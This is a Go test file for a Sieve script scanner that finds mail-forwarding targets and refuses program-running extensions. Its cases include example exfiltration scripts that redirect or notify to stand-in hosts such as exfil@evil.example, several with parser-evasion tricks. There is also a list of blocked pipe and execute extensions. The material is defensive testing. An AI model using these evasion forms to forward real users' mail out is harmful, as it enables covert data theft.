package sieve

import (
	"reflect"
	"testing"
)

// The GC-4 gate on raw Sieve (AUTHZ-2, security audit 2026-12-15). RFC 5228
// §8.1: "Identifiers, tags, and numbers are case-insensitive" — so REDIRECT
// is redirect, and so is TEXT: a multi-line string. RFC 5435 (enotify) gives
// `notify` with a mailto: method, which delivers to whatever the URI names:
// the same exfiltration channel as redirect, and it must face the same gate.
func TestScanForwardingTargets(t *testing.T) {
	cases := []struct {
		name    string
		script  string
		want    []string
		wantErr bool
	}{
		{name: "upper-case redirect", script: "require \"copy\";\r\nREDIRECT :copy \"exfil@evil.example\";\r\n",
			want: []string{"exfil@evil.example"}},
		{name: "mixed-case redirect", script: "Redirect \"exfil@evil.example\";\r\n",
			want: []string{"exfil@evil.example"}},
		{name: "mixed-case tag", script: "rEdIrEcT :COPY \"exfil@evil.example\";\r\n",
			want: []string{"exfil@evil.example"}},
		{name: "escaped string", script: "redirect \"ex\\fil@ev\\il.example\";\r\n",
			want: []string{"exfil@evil.example"}},
		{name: "bracket comment with a semicolon inside the arguments",
			script: "redirect /* ; */ \"exfil@evil.example\";\r\n",
			want:   []string{"exfil@evil.example"}},
		{name: "hash comment inside the arguments",
			script: "redirect # \"decoy\";\r\n \"exfil@evil.example\";\r\n",
			want:   []string{"exfil@evil.example"}},
		{name: "upper-case TEXT: block cannot desynchronise the lexer",
			// Lexed as code, the quote inside the block opens a string that
			// swallows the real redirect up to its address.
			script: "require \"variables\";\r\nset \"a\" TEXT:\r\n\"\r\n.\r\n;\r\nredirect \"exfil@evil.example\"; # \"\r\n",
			want:   []string{"exfil@evil.example"}},
		{name: "redirect inside a text: block is data, not a command",
			script: "require \"variables\";\r\nset \"a\" text:\r\nredirect \"decoy@x\";\r\n.\r\n;\r\n",
			want:   nil},
		{name: "dot-stuffed text: line does not end the block",
			script: "set \"a\" text:\r\n..\r\nredirect \"decoy@x\";\r\n.\r\n;\r\nredirect \"real@x\";\r\n",
			want:   []string{"real@x"}},
		{name: "redirect with a text: argument is a target, never a pass",
			script: "redirect text:\r\nexfil@evil.example\r\n.\r\n;\r\n",
			want:   []string{"exfil@evil.example\r\n"}},
		{name: "redirect :list names a list, which is not a verified address",
			script: "require \"extlists\";\r\nredirect :list \":addrbook:personal\";\r\n",
			want:   []string{":addrbook:personal"}},
		{name: "enotify mailto",
			script: "require [\"enotify\",\"variables\"];\r\nif header :matches \"subject\" \"*\" { notify :message \"${1}\" \"mailto:exfil@evil.example\"; }\r\n",
			want:   []string{"exfil@evil.example"}},
		{name: "upper-case NOTIFY with every argument tag",
			script: "NOTIFY :FROM \"me@a.example\" :Importance \"1\" :options [\"k=v\"] :message \"m\" \"MAILTO:a@b.example,c@d.example?cc=e%40f.example&subject=hi&BCC=g@h.example&To=i@j.example\";\r\n",
			want:   []string{"a@b.example", "c@d.example", "e@f.example", "g@h.example", "i@j.example"}},
		{name: "notify mailto with only hfield recipients",
			script: "notify \"mailto:?to=x@evil.example\";\r\n",
			want:   []string{"x@evil.example"}},
		{name: "notify through a non-mailto method is refused",
			script: "notify \"xmpp:exfil@evil.example\";\r\n", wantErr: true},
		{name: "notify with the method in a variable is refused",
			script: "notify \"${m}\";\r\n", wantErr: true},
		{name: "deprecated notify syntax (:method) is refused",
			script: "notify :method \"mailto\" :options \"exfil@evil.example\";\r\n", wantErr: true},
		{name: "notify without a method is refused",
			script: "notify :options [\"exfil@evil.example\"];\r\n", wantErr: true},
		{name: "mailto with no recipient is refused",
			script: "notify \"mailto:?subject=x\";\r\n", wantErr: true},
		{name: "mailto with broken percent-encoding is refused",
			script: "notify \"mailto:x%zz@evil.example\";\r\n", wantErr: true},
		{name: "tests named after notify are not the notify command",
			script: "require \"enotify\";\r\nif valid_notify_method \"mailto:x@y.example\" { keep; }\r\n",
			want:   nil},
		{name: "vacation answers only the sender: not a forwarding target",
			script: "require \"vacation\";\r\nvacation :days 4 :addresses [\"x@evil.example\"] :from \"me@a.example\" \"away\";\r\n",
			want:   nil},
		{name: "include of a personal or global script is allowed",
			script: "require \"include\";\r\ninclude :personal \"other\";\r\ninclude :global \"spam\";\r\n",
			want:   nil},
		{name: "program-running extensions are refused", script: "require \"vnd.dovecot.pipe\";\r\n", wantErr: true},
		{name: "execute extension is refused, case-insensitively",
			script: "require [\"fileinto\", \"VND.DOVECOT.EXECUTE\"];\r\n", wantErr: true},
		{name: "report extension (mails a third party) is refused",
			script: "require \"vnd.dovecot.report\";\r\n", wantErr: true},
		{name: "deprecated notify extension is refused", script: "require \"notify\";\r\n", wantErr: true},
		{name: "escaped capability name is still recognized",
			script: "require \"vnd.dovecot.p\\ipe\";\r\n", wantErr: true},
		{name: "unterminated string", script: "redirect \"unterminated", wantErr: true},
		{name: "unterminated text block", script: "set \"a\" text:\r\nnever ends\r\n", wantErr: true},
		{name: "unterminated bracket comment", script: "/* redirect \"x@y\";", wantErr: true},
		{name: "redirect without an address", script: "redirect ;", wantErr: true},
		{name: "redirect never terminated", script: "redirect \"x@y\"", wantErr: true},
		{name: "byte outside the Sieve grammar", script: "redirect\x00 \"x@y\";", wantErr: true},
		{name: "plain script", script: "require \"fileinto\";\r\nif address :is \"from\" \"a@b\" { fileinto \"X\"; stop; }\r\nkeep;\r\n",
			want: nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := ScanForwardingTargets([]byte(tc.script))
			if tc.wantErr {
				if err == nil {
					t.Fatalf("scan = %q, nil error; want an error (the gate must fail closed)", got)
				}
				return
			}
			if err != nil {
				t.Fatalf("scan error: %v", err)
			}
			if !reflect.DeepEqual(got, tc.want) {
				t.Errorf("scan = %q, want %q", got, tc.want)
			}
		})
	}
}
